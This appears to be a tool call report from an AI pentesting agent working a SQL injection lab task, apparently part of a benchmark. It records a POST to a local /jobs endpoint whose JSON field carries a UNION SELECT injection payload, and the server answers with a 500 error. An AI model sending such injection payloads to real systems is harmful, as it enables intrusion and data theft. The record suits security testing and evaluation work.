# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3N3c4b95H79AgFqRTewmPU5EfDT
- **Identifier**: probe_union

## Parameters

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type":"back-end'' UNION SELECT 1,2,3,4--"}'
concurrent: 5
content-type: application/json
delay-seconds: 0
form: {}
fuzztag: false
https: auto
max-body-size: 4096
max-requests: 100
method: POST
query: {}
redirect-times: 3
runtime_id: 29c2f780-3ef8-41ed-bef3-c1290b2f604c
timeout: 10
url: http://127.0.0.1:8000/jobs
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 21,
  "duration_ms": 5,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 500,
  "transport_error": null
}

OBSERVATIONS:
[info] request: POST http://127.0.0.1:8000/jobs
[info] request packet (273 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 47

{"job_type":"back-end' UNION SELECT 1,2,3,4--"}
[info] response: HTTP/1.1 500 Internal Server Error (body size: 21)
[info] response packet (174 bytes):
HTTP/1.1 500 Internal Server Error
date: Sat, 05 Dec 2026 13:56:42 GMT
server: uvicorn
content-type: text/plain; charset=utf-8
Content-Length: 21

Internal Server Error


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-215524_pid1366211/aispace/1_session_20261205_29c2f/task_react-http1270018000a_simple_sqli_ex-3N3c16Sj/tool_calls/5_do_http_request_probe_union/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-215524_pid1366211/aispace/1_session_20261205_29c2f/task_react-http1270018000a_simple_sqli_ex-3N3c16Sj/tool_calls/5_do_http_request_probe_union/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-215524_pid1366211/aispace/1_session_20261205_29c2f/task_react-http1270018000a_simple_sqli_ex-3N3c16Sj/tool_calls/5_do_http_request_probe_union/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-215524_pid1366211/aispace/1_session_20261205_29c2f/task_react-http1270018000a_simple_sqli_ex-3N3c16Sj/tool_calls/5_do_http_request_probe_union/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-215524_pid1366211/aispace/1_session_20261205_29c2f/task_react-http1270018000a_simple_sqli_ex-3N3c16Sj/tool_calls/5_do_http_request_probe_union/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-215524_pid1366211/aispace/1_session_20261205_29c2f/task_react-http1270018000a_simple_sqli_ex-3N3c16Sj/tool_calls/5_do_http_request_probe_union/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261205-215524_pid1366211/aispace/1_session_20261205_29c2f/task_react-http1270018000a_simple_sqli_ex-3N3c16Sj/tool_calls/5_do_http_request_probe_union/manifest.json)
